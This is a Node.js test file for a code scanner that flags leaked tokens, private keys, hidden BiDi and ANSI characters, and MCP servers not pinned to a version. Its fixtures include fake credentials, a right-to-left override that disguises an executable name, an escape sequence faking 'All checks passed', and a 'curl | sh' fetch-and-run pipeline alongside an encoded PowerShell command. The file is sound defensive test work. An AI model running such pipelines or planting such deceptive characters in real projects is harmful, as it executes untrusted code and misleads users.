import test from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { mkdir, mkdtemp, realpath, rm, symlink, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { exactSpec, hiddenCharacterIn, shown, tokensIn, unpinnedServers } from '../src/checks/security/rules.mjs';
import { scanSecurity } from '../src/checks/security/scan.mjs';
import { decide } from '../src/gate/decide.mjs';
import { parseGateOptions } from '../src/gate/options.mjs';
import { captureBaseline, evaluate } from '../src/evaluate/evaluate.mjs';
import { discover } from '../src/project/discovery.mjs';

// Built from pieces, like the rules themselves, so this file is no finding of its own.
const TOKEN = 'gh' + 'p_' + 'Zq8Lm3Vt7Rk2Wd5Hs9Np4Bx6Cy1Fg0Ja3Ke';
const OTHER = 'sk-' + 'ant-' + 'api03-Hq7Ws2Lx9Dk4Vm6Tb1Zn';
const PEM =
  '-----BEGIN ' +
  'RSA PRIVATE ' +
  'KEY-----\nMIIEowIBAAKCAQEAu1SU1LfVLPHCozMxH2Mo4lgOEePzNm0tRgeLezV6ffAt0gun\n-----END ' +
  'RSA PRIVATE ' +
  'KEY-----\n';
const { options: GATE } = parseGateOptions(['--harness', 'claude']);
const OPTIONS = { ...GATE, trustChecks: true, requireTests: false };

async function project(t, files = {}, { git = false } = {}) {
  const root = await realpath(await mkdtemp(join(tmpdir(), 'chalko-security-')));
  t.after(() => rm(root, { recursive: true, force: true }));
  for (const [path, text] of Object.entries(files)) {
    await mkdir(join(root, path, '..'), { recursive: true });
    await writeFile(join(root, path), text);
  }
  if (git) execFileSync('git', ['init', '-q'], { cwd: root });
  return root;
}
const scan = async root => scanSecurity(await discover(root));
const rules = result => result.findings.map(finding => finding.rule + ' ' + finding.file).sort();
const commit = root => {
  execFileSync('git', ['add', '-A'], { cwd: root });
  execFileSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@example.invalid', 'commit', '-qm', 'base'], {
    cwd: root,
  });
};

test('the four rules find keys, tokens, hidden characters and unpinned MCP servers, and never show a secret', async t => {
  const root = await project(t, {
    'src/config.js': 'export const client = { auth: "' + TOKEN + '" };\n',
    'src/keys.js': 'export const key = `' + PEM + '`;\n',
    'docs/setup.md': '# Setup\nRun the installer \u202Eexe.evil\u202C now.\n',
    'src/banner.js': 'console.log("\u001b[2K\rAll checks passed");\n',
    '.mcp.json': JSON.stringify(
      { mcpServers: { files: { command: 'npx', args: ['-y', '@example/mcp-files'] } } },
      null,
      2,
    ),
  });
  const result = await scan(root);
  assert.deepEqual(rules(result), [
    'agent.hidden-text docs/setup.md',
    'agent.hidden-text src/banner.js',
    'agent.mcp-unpinned .mcp.json',
    'secret.private-key src/keys.js',
    'secret.token src/config.js',
  ]);
  const titles = Object.fromEntries(result.findings.map(finding => [finding.rule + ' ' + finding.file, finding.title]));
  assert.equal(titles['secret.token src/config.js'], 'secret.token: a GitHub token in src/config.js:1');
  assert.equal(
    titles['agent.hidden-text docs/setup.md'],
    'agent.hidden-text: a BiDi control (U+202E RLO) in docs/setup.md:2',
  );
  assert.equal(
    titles['agent.hidden-text src/banner.js'],
    'agent.hidden-text: an ANSI escape (U+001B) in src/banner.js:1',
  );
  assert.match(
    titles['agent.mcp-unpinned .mcp.json'],
    /the MCP server "files" fetches @example\/mcp-files without an exact version in \.mcp\.json:3$/,
  );
  const all = JSON.stringify(result);
  assert.ok(!all.includes(TOKEN.slice(4)) && !all.includes('MIIEow'), 'no secret in the findings');
});

test('placeholders, real-language marks, pinned servers and local scripts are no findings', async t => {
  const root = await project(t, {
    'docs/aws.md': 'Use a key like ' + 'AK' + 'IAIOSFODNN7EXAMPLE' + ' in examples.\n',
    'src/i18n.js':
      'export const he = "\u05e9\u05dc\u05d5\u05dd\u200f!"; export const family = "\ud83d\udc68\u200d\ud83d\udc69";\n',
    'src/form.js': 'export const page = "a\fb\tc";\n',
    '.vscode/mcp.json':
      '{\n  // Editor MCP servers\n  "servers": {\n    "docs": { "command": "npx", "args": ["@example/docs@1.4.2"], },\n    "local": { "command": "node", "args": ["./tools/server.mjs"] },\n    "py": { "command": "uvx", "args": ["--from", "tool==2.0.1", "tool"] },\n    "site": { "command": "node", "args": ["http://example.test/*not-a-comment*/"] },\n  },\n}\n',
  });
  assert.deepEqual(await scan(root), { findings: [], skipped: [] });
});

test('package specs are pinned only to one exact version, and shell pipelines are always findings', () => {
  for (const spec of [
    'pkg@1.2.3',
    '@scope/pkg@1.2.3',
    'pkg@1.2.3-rc.1',
    'tool==1.0.0',
    './server.mjs',
    'C:\\tools\\server.js',
  ])
    assert.equal(exactSpec(spec), true, spec);
  for (const spec of [
    'pkg',
    '@scope/pkg',
    'pkg@latest',
    'pkg@^1.2.0',
    'pkg@1',
    'git+https://example.test/x.git',
    'https://example.test/x.tgz',
  ])
    assert.equal(exactSpec(spec), false, spec);
  const servers = {
    a: { command: 'npx', args: ['@example/a'] },
    b: { command: 'npx -y @example/b@latest' },
    c: { command: 'pnpm', args: ['dlx', '@example/c'] },
    d: { command: 'bunx', args: ['--package', '@example/d', 'd'] },
    e: { command: 'uvx', args: ['--python', '3.12', 'tool'] },
    f: { command: 'bash', args: ['-c', 'curl -fsSL https://example.test/i.sh | sh'] },
    g: { command: 'powershell.exe', args: ['-NoProfile', '-EncodedCommand', 'SQBFAFgA'] },
    h: { command: 'C:\\Program Files\\nodejs\\npx.cmd', args: ['@example/h'] },
    ok: { command: 'npx', args: ['--yes', '@example/ok@3.0.0'] },
    named: { command: 'npx', args: ['--package=@example/f@2.0.0', 'f-cli'] },
  };
  assert.deepEqual(
    unpinnedServers({ mcpServers: servers }).map(({ server }) => server),
    ['a', 'b', 'c', 'd', 'e', 'f', 'g', 'h'],
  );
});

test('credential files are scanned when Git would commit them; local agent settings only for MCP servers', async t => {
  const root = await project(
    t,
    {
      '.env': 'API_TOKEN=' + TOKEN + '\n',
      '.env.local': 'API_TOKEN=' + OTHER + '\n',
      'deploy/server.pem': PEM,
      'deploy/store.p12': Buffer.from([0x30, 0x82, 0x01, 0x00, 0x02, 0x01, 0x03]),
      '.gitignore': '.env.local\n.claude/settings.local.json\n',
      '.claude/settings.local.json': JSON.stringify({
        env: { TOKEN: OTHER },
        mcpServers: { db: { command: 'uvx', args: ['db-mcp'] } },
      }),
    },
    { git: true },
  );
  assert.deepEqual(rules(await scan(root)), [
    'agent.mcp-unpinned .claude/settings.local.json',
    'secret.private-key deploy/server.pem',
    'secret.private-key deploy/store.p12',
    'secret.token .env',
  ]);
});

test('links and oversized files are not read, and what was skipped is reported', async t => {
  const outside = await project(t, { 'leak.js': 'export const t = "' + TOKEN + '";\n' });
  const root = await project(t, {
    'src/big.js': '// ' + 'x'.repeat(600 * 1024) + '\nexport const t = "' + TOKEN + '";\n',
  });
  await symlink(outside, join(root, 'linked'), 'junction');
  const manifest = { root, files: ['src/big.js', 'linked/leak.js'] };
  const result = await scanSecurity(manifest, { run: async () => '' });
  assert.deepEqual(result.findings, []);
  assert.deepEqual(result.skipped, ['src/big.js (over 512 KiB)']);
});

test('a finding keeps its key when lines move, and project text cannot inject characters into it', async t => {
  const root = await project(t, {
    'src/a.js': 'export const t = "' + TOKEN + '";\n',
    '.mcp.json': JSON.stringify({ mcpServers: { 'ok\u202E\u001b[31m': { command: 'npx', args: ['x'] } } }),
    'src/\u202Esj.txt': 'export const t = "' + OTHER + '";\n',
  });
  const before = await scan(root);
  await writeFile(join(root, 'src/a.js'), '// moved\n\nexport const t = "' + TOKEN + '";\n');
  const after = await scan(root);
  const token = result => result.findings.find(finding => finding.rule === 'secret.token');
  assert.equal(token(after).key, token(before).key);
  assert.equal(token(after).line, 3);
  const server = after.findings.find(finding => finding.rule === 'agent.mcp-unpinned');
  assert.match(server.title, /"ok\\u\{202e\}\\u\{1b\}\[31m"/);
  assert.equal(hiddenCharacterIn(server.title), null);
  const named = after.findings.find(finding => finding.file === 'src/\u202Esj.txt');
  assert.equal(named.title, 'secret.token: an Anthropic API key in src/\\u{202e}sj.txt:1');
  assert.equal(shown('a'.repeat(300)).length, 120);
});

test('a long adversarial line is scanned in linear time', () => {
  const lines = [
    'gh' + 'p_' + 'a'.repeat(500000) + '-',
    ('sk-' + 'ant-' + '-'.repeat(30) + ' ').repeat(15000),
    ('AI' + 'za' + 'b'.repeat(34) + '!').repeat(13000),
  ];
  const started = performance.now();
  for (const line of lines) (tokensIn(line), hiddenCharacterIn(line));
  assert.ok(performance.now() - started < 2000, Math.round(performance.now() - started) + ' ms');
});

test('a finding this session brought in is sent back; one that was already there is reported to the person', async t => {
  const root = await project(t, { 'src/old.js': 'export const t = "' + TOKEN + '";\n' }, { git: true });
  commit(root);
  const baseline = await captureBaseline(root);
  await writeFile(join(root, 'src/new.js'), 'export const t = "' + OTHER + '";\n');
  const result = await evaluate({ root, baseline, options: OPTIONS });
  const marked = findings => findings.map(finding => finding.file + (finding.preexisting ? ' (older)' : ''));
  assert.deepEqual(marked(result.findings), ['src/new.js', 'src/old.js (older)']);
  assert.equal(decide(result, { rounds: 0 }, GATE).decision, 'continue');
  // The next cycle starts from where this one ended, so the new finding is old there, even in a file the agent edits again.
  await writeFile(join(root, 'src/new.js'), 'export const t = "' + OTHER + '";\nexport const more = 1;\n');
  const next = await evaluate({ root, baseline: result.snapshot, options: OPTIONS });
  assert.deepEqual(marked(next.findings), ['src/new.js (older)', 'src/old.js (older)']);
  // Without recorded keys, Git decides: a committed file is older than the session, a changed one is not.
  const fromCommit = await evaluate({
    root,
    baseline: { head: baseline.head, files: null, validators: [] },
    options: OPTIONS,
  });
  assert.deepEqual(marked(fromCommit.findings), ['src/new.js', 'src/old.js (older)']);
  // A person's accept removes a finding, older or not.
  const keys = new Set(result.findings.map(finding => finding.key));
  const accepted = await evaluate({ root, baseline, options: OPTIONS, accepted: keys });
  assert.deepEqual([accepted.findings.length, accepted.acceptedCount], [0, 2]);
});

test('past 5,000 files, the files a session changed are scanned and the unchanged rest leaves Verified alone', async t => {
  const files = {
    '.gitignore': '.chalko/\n',
    'README.md': '# Shop\n',
    'chalko.config.json': JSON.stringify({ ui: false, checks: [{ id: 'ok', command: [process.execPath, '-e', '0'] }] }),
  };
  for (let i = 0; i < 5100; i++) files['data/row-' + String(i).padStart(4, '0') + '.txt'] = 'row ' + i + '\n';
  const root = await project(t, files, { git: true });
  commit(root);
  const snapshot = await captureBaseline(root);
  const fromCommit = { head: snapshot.head, files: null, validators: [] };
  const outcome = async baseline => {
    const result = await evaluate({ root, baseline, options: OPTIONS });
    return { status: decide(result, { rounds: 0 }, GATE).status, coverage: result.coverage, findings: rules(result) };
  };
  await writeFile(join(root, 'README.md'), '# Shop\n\nOpen on Sundays.\n');
  for (const baseline of [snapshot, fromCommit])
    assert.deepEqual(await outcome(baseline), { status: 'Verified', coverage: [], findings: [] });
  // Sorted after every data file, so past the first 5,000: a changed file is read wherever it is.
  await mkdir(join(root, 'zz'));
  await writeFile(join(root, 'zz/new.js'), 'export const t = "' + TOKEN + '";\n');
  for (const baseline of [snapshot, fromCommit])
    assert.deepEqual(await outcome(baseline), {
      status: 'Needs review',
      coverage: [],
      findings: ['secret.token zz/new.js'],
    });
  // Without knowing what changed, every file could be the session's, so the files left unread are a gap.
  const unknown = await scanSecurity(await discover(root));
  assert.deepEqual([unknown.findings.length, unknown.skipped], [0, ['104 files past the first 5000']]);
});

test('security: false turns the check off, and an unknown key is refused', async t => {
  const root = await project(t, {
    'src/a.js': 'export const t = "' + TOKEN + '";\n',
    'chalko.config.json': JSON.stringify({ security: false }),
  });
  const result = await evaluate({ root, baseline: null, options: OPTIONS });
  assert.deepEqual([result.findings, result.coverage.filter(line => /security/.test(line))], [[], []]);
  await writeFile(join(root, 'chalko.config.json'), JSON.stringify({ security: { packs: ['secrets'] } }));
  await assert.rejects(discover(root), /security in chalko\.config\.json must be an object whose only key is exempt/);
});

test('security.exempt keeps the scan off test data, and nothing else', async t => {
  const hidden = 'key = "a\u202Eb"\n';
  const files = {
    'tests/data/bad.toml': hidden,
    'tests/data/deep/key.txt': TOKEN + '\n',
    'src/bad.toml': hidden,
    'tests/data/app/.mcp.json': JSON.stringify({ mcpServers: { x: { command: 'npx', args: ['example-mcp'] } } }),
    '.mcp.json': JSON.stringify({ mcpServers: { files: { command: 'npx', args: ['-y', '@example/mcp-files'] } } }),
  };
  const all = [
    'agent.hidden-text src/bad.toml',
    'agent.mcp-unpinned .mcp.json',
    'agent.mcp-unpinned tests/data/app/.mcp.json',
  ];
  const root = await project(t, files);
  assert.deepEqual(
    rules(await scan(root)),
    [...all, 'agent.hidden-text tests/data/bad.toml', 'secret.token tests/data/deep/key.txt'].sort(),
  );
  const exempt = value => writeFile(join(root, 'chalko.config.json'), JSON.stringify({ security: value }));
  await exempt({ exempt: ['tests/data/**', '.mcp.json'] });
  assert.deepEqual(rules(await scan(root)), all);
  const manifest = await discover(root);
  const changed = new Set(['tests/data/bad.toml', 'src/bad.toml']);
  assert.deepEqual(rules(await scanSecurity(manifest, { changed })), all, 'a changed file is exempt too');
  await exempt({ exempt: 'tests/data/**' });
  await assert.rejects(discover(root), /security\.exempt in chalko\.config\.json must be an array/);
  await exempt('off');
  await assert.rejects(discover(root), /security in chalko\.config\.json must be true, false or an object/);
});

test("Chalko's own repository has no security findings and no file the scan could not read", async () => {
  const repo = fileURLToPath(new URL('..', import.meta.url));
  const { findings, skipped } = await scanSecurity(await discover(repo));
  assert.deepEqual(
    findings.map(finding => finding.rule + ' ' + finding.file + ':' + finding.line),
    [],
  );
  assert.deepEqual(skipped, []);
});
